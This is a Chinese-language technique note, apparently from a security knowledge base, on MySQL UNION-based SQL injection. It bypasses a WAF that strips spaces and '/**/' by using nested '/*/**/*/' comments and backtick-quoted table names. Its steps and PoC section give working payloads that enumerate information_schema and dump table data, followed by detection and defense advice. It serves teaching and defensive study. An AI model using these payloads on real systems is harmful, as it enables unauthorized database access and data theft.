---
id: web-generic-sqli-nested-comment-space-bypass-backtick-table
title: SQL 注入空格被过滤且 /**/ 被替换为空：用 /*/**/*/ 嵌套注释充当空格、反引号包裹含特殊字符表名
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-nested-comment-space-substitute
tags:
- sqli
- waf-bypass
- mysql
- comment
- union
- backtick
- sql-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1169
  verified_at: '2026-12-13T16:19:25+08:00'
  notes: 已对照原文SQL注入题节与图14核对：1#1/11/1--探测、#被替换为空、空格被过滤、-1union/*/**/*/select/*/**/*/1,2,3,4回显2和4、table_schema/user表名、反引号包裹含?表名均一致；已修正原文未证明的“大小写混淆绕过关键字”表述（原文混合大小写那次因空格失败，最终payload用小写），改标为可选变体；未填versions（原文无版本）。未验证点：未连库复跑。
url: /docs/web/generic/sqli/web-generic-sqli-nested-comment-space-bypass-backtick-table/
draft: false
kb_aliases:
- /*/**/*/ 绕过注释过滤
- 嵌套注释替代空格
- 反引号包裹特殊表名
- comment space bypass
---

## 一句话结论

当注入点过滤空格、并把 `/**/` 直接替换为空时，仍可用 `/*/**/*/` 充当词法分隔：过滤器的单遍替换去掉内层 `/**/` 后，外层恰好剩下一个合法注释 `/**/`，MySQL 解析时等同于空格；配合反引号包裹含 `?` 等特殊字符的表名，即可完成 UNION 注入并拖出数据。

## 原理

- **注释可当空格**：MySQL 的 `/**/` 注释可以出现在 token 之间充当分隔，很多 WAF 因此把 `/**/` 加入"替换为空"的过滤列表。
- **嵌套注释的构造**：`/*/**/*/` 的字符序列是 `/*` + `/**/` + `*/`。过滤器的单遍替换删除中间那段 `/**/` 后，剩余 `/*` + `*/` = `/**/`——在 MySQL 中仍是注释。由于替换只做一遍，产物不会被再次处理，于是得到"过滤后仍存活"的空格替代。
- **关键字大小写**：MySQL 关键字本身不区分大小写；原文试过 `uniOn seLect` 混排，但该次失败是空格过滤所致，真正生效的是注释替代空格；若目标关键字黑名单大小写敏感，混排可作为可选变体。
- **反引号包裹标识符**：表名/列名含 `?`、特殊符号或与关键字同名时，用反引号包裹（如 `` `us???er` ``），让解析器按标识符处理，而不是当作运算符/通配符或语法错误。
- **为什么成立**：过滤在"文本替换"层与"SQL 解析"层对注释/标识符的识别不一致——替换动作把输入改造成另一个合法注释，反引号则让特殊表名按标识符解析。

## 触发条件

- 注入点对空格做了过滤或替换，且对 `/**/` 做"替换为空"（单遍替换）。
- 关键字过滤大小写敏感，或未对大小写变体做归一化。
- 目标为 MySQL/MariaDB，注入位置可 UNION 或有回显/可转盲注。
- 目标表/列名含特殊字符，需要反引号包裹。

## 利用步骤

1. 探测过滤规则：提交 `1`、`1#1`、`11`、`1-- 1`，观察 `#` 是否被替换为空、空格是否失效、是否回显 error/notfound 差异。
2. 用嵌套注释替代空格确认列位：`-1'union/*/**/*/select/*/**/*/1,2,3,4-- `，观察回显位（原文回显 2、4）。
3. 枚举库名/表名/列名，例如：`-1'union/*/**/*/select/*/**/*/1,2,3,group_concat(table_name)/*/**/*/from/*/**/*/information_schema.tables/*/**/*/where/*/**/*/table_schema/*/**/*/=/*/**/*/'<db>'-- `。
4. 遇到含 `?` 等特殊字符的表名用反引号包裹：`` ... from `us???er` ``。
5. 读取目标字段：`group_concat(<column>)` 或时间/布尔盲注替代。

## PoC

```sql
-- 判断回显位（空格全部用 /*/**/*/ 替代）
-1'union/*/**/*/select/*/**/*/1,2,3,4--

-- 拖表名（<db> 为目标库）
-1'union/*/**/*/select/*/**/*/1,2,3,group_concat(table_name)/*/**/*/from/*/**/*/information_schema.tables/*/**/*/where/*/**/*/table_schema/*/**/*/=/*/**/*/'<db>'--

-- 表名含 ? 时用反引号包裹
-1'union/*/**/*/select/*/**/*/1,2,3,group_concat(column_name)/*/**/*/from/*/**/*/information_schema.columns/*/**/*/where/*/**/*/table_name/*/**/*/=/*/**/*/'<table>'--
-1'union/*/**/*/select/*/**/*/1,2,3,group_concat(id,username,content)/*/**/*/from/*/**/*/`<t?bl>`--
```

说明：以上为原文按目标结构调整后的 payload 骨架，`/*/**/*/` 在"`/**/` 替换为空"的单遍过滤下仍保持为合法注释；PoC 未在本机执行。

## 变体与关联

- 变体：若 `/**/` 未被过滤，直接用 `/**/` 替代空格；若过滤器做多遍替换或正则归一化，可尝试更深嵌套、`/*!50000*/` 版本注释或 MySQL 特有的其它分隔符。
- 变体：无回显时把 UNION 换成布尔/时间盲注条件，注释替代空格的做法同样适用。
- 关联：[[web-generic-sqli-login-paren-space-mid-from-for-time-blind]]（同样面对空格/逗号过滤，用括号与 `mid(str from N for 1)` 替代）；[[web-generic-sqli-postgresql-syntax-waf-bypass]]（不同数据库的语法层 WAF 绕过思路）。
- 边界：WAF 先做重复替换直到字符串稳定、或对注释做统一归一化后再检测时，嵌套注释失效；非 MySQL 数据库需换用对应注释语法。

## 检测与防御

- 检测：参数中出现 `/*/**/*/`、版本注释 `/*!`、关键字大小写混排等绕过特征；对输入做反复归一化后与原始输入比对，差异过大即告警。
- 防御：使用参数化查询/预编译消除注入；WAF 对注释与空白做归一化（反复替换至稳定）再匹配关键字；数据库账号最小权限；错误信息不回显。
